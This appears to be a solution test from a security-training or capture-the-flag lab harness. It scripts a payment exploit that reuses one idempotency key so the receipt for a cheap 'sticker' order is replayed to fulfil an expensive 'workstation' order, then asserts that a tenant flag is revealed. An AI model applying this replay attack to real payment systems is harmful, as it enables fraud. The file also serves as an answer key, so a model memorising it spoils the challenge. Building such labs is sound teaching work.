import { assert, type Ctx } from '../../cli/harness.ts';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  await c.post('/api/orders', { item: 'sticker' });
  await c.post('/api/orders', { item: 'workstation' });
  const pay = (id: number) =>
    c.req('/api/orders/' + id + '/pay', {
      method: 'POST',
      headers: { 'idempotency-key': 'k1' },
      body: JSON.stringify({ method: 'credit' }),
    });
  await pay(1);
  const receipt = (await pay(2)).json().receipt;
  const r = await c.post('/api/orders/2/fulfil', { receipt });
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
